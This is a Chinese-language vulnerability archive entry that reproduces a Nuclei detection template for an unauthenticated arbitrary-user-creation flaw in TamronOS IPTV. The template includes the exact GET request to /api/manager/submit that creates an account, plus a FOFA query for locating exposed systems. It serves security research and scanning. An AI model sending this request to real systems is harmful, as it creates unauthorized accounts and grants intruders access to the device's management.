---
title: 'tamronos-user-creation: TamronOS IPTV - Arbitrary User Creation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: TamronOS IPTV
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tamronos-user-creation.yaml
biupoc_url: https://poc.biu.life/ti/6bSRURKbfusf0uEbNL10csz6vvdLhar4nTYoRV1w4ki59yegBjbQQvcmXTMa2V0Ws1Co_IijmLDfWzDuMsCfvQzBPf_oHoUI0WnKT4pl
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tamronos-user-creation.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/TamronOS%20IPTV%E7%B3%BB%E7%BB%9F%20submit%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%88%9B%E5%BB%BA%E6%BC%8F%E6%B4%9E.md
- http://www.tamronos.com/wike/
- http://www.tamronos.com/tutorials
---

# tamronos-user-creation: TamronOS IPTV - Arbitrary User Creation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6bSRURKbfusf0uEbNL10csz6vvdLhar4nTYoRV1w4ki59yegBjbQQvcmXTMa2V0Ws1Co_IijmLDfWzDuMsCfvQzBPf_oHoUI0WnKT4pl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TamronOS IPTV
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Unathenticated attackers can create multiple users in TamronOS IPTV.

## PoC

```yaml
id: tamronos-user-creation

info:
  name: TamronOS IPTV - Arbitrary User Creation
  author: pussycat0x
  severity: high
  description: Unathenticated attackers can create multiple users in TamronOS IPTV.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/TamronOS%20IPTV%E7%B3%BB%E7%BB%9F%20submit%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%88%9B%E5%BB%BA%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="TamronOS-IPTV系统"
  tags: tamronos,misconfig,iptv,vuln
variables:
  username: "{{to_lower(rand_text_alphanumeric(6))}}"
  password: "{{rand_text_alphanumeric(12)}}"

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/manager/submit?group=1&username={{username}}&password={{password}}"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"suc":true'
          - '"msg":"\u6210\u529f"'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100bdb16f6ee0d892a603b1ea8711b26457ed45201c7d7e6c4f0c682c09a22418c1022025dec3ee11a07228b4f9c856515a8c026b00fe4a06bb955a02b493b7c2b2c18a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tamronos-user-creation-tamronos-iptv-arbitrary-user-creation.yaml`](../../pocs/2025/2025_tamronos-user-creation-tamronos-iptv-arbitrary-user-creation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tamronos-user-creation.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/TamronOS%20IPTV%E7%B3%BB%E7%BB%9F%20submit%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%88%9B%E5%BB%BA%E6%BC%8F%E6%B4%9E.md
- http://www.tamronos.com/wike/
- http://www.tamronos.com/tutorials
